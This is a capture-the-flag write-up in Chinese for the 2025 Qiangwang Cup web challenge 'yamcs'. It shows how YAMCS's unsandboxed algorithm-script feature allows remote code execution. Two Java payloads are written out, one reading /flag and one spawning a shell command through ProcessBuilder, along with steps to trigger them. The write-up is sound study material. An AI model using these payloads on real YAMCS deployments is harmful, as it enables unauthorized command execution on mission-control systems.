---
赛事: 强网杯（第九届）
年份: 2025
阶段: 初赛
题目: yamcs
方向: Web
来源: https://sakuraraindrop.github.io/2025/11/04/强网杯S9-web, https://cn-sec.com/archives/4597026.html, https://cn-sec.com/archives/4597169.html
抓取时间: 2026-12-13
完整度: 完整
---

# yamcs / Web

## 题面
> How to rce?

## 分析

### 1. 找可执行代码的地方
YAMCS（一个航天任务控制系统）有「算法脚本」功能：可以在 Web UI 里编辑一段 Java 风格的脚本，服务端会编译执行。

路径（sakura 版）：
```
/algorithms/myproject/copySunsensor/-/summary?c=myproject__realtime
```
SAINTSEC 版：`myproject → Algorithms → /myproject/copySunsensor`。

默认脚本是：
```java
out0.setFloatValue(in.getEngValue().getFloatValue());
```
把它改成 `out0.setFloatValue(1);`，在 `Trace → Runs` 里能看到输出 —— 说明脚本确实被执行。

### 2. 直接读 /flag
既然脚本能跑任意 Java，直接读文件并把内容塞进输出变量：

```java
out0.setStringValue((String) java.util.concurrent.ForkJoinPool.commonPool()
    .submit(new java.util.concurrent.Callable() {
        public Object call() throws Exception {
            return new String(
                java.nio.file.Files.readAllBytes(java.nio.file.Paths.get("/flag")),
                java.nio.charset.StandardCharsets.UTF_8);
        }
    }).join());
```

SAINTSEC 版用 `ProcessBuilder` 起子进程：
```java
try {
    ProcessBuilder pb = new ProcessBuilder("/bin/sh", "-c", "cat /flag");
    pb.redirectErrorStream(true);
    Process p = pb.start();
    java.io.BufferedReader reader = new java.io.BufferedReader(
        new java.io.InputStreamReader(p.getInputStream(), java.nio.charset.StandardCharsets.UTF_8));
    StringBuilder sb = new StringBuilder();
    String line;
    while ((line = reader.readLine()) != null) sb.append(line).append('\n');
    int rc = p.waitFor();
    sb.append("EXIT_CODE=").append(rc);
    out0.setStringValue(sb.toString());
} catch (java.io.IOException e) {
    out0.setStringValue("IOException: " + e.getMessage());
}
```

### 3. 触发
1. 把 payload 贴进 Text 栏 → `Save`；
2. 切到 `Trace` 标签 → `Start trace`；
3. 刷新页面（或看 Runs），输出就在 `out0` 里。

### 4. 为什么能直接读 /flag
容器里 YAMCS 以 root 或对 `/flag` 可读的用户运行，且算法脚本没有沙箱（YAMCS 的 `ScriptAlgorithm` 用的是 Nashorn/JSR-223 或直接 Java 编译，默认全权限）。

## 脚本
`payload.java`（脚本内容）。

## flag
公开题解未给出 flag 明文。

## 备注
- 附件里只有一个 491 字节的 `Dockerfile`（环境由平台下发），没有源码 —— 说明本题是纯黑盒。「How to rce?」的答案就是：找那个「用户可编辑脚本」的功能。
- YAMCS 的算法功能在真实部署里也是高危面（默认无沙箱）。
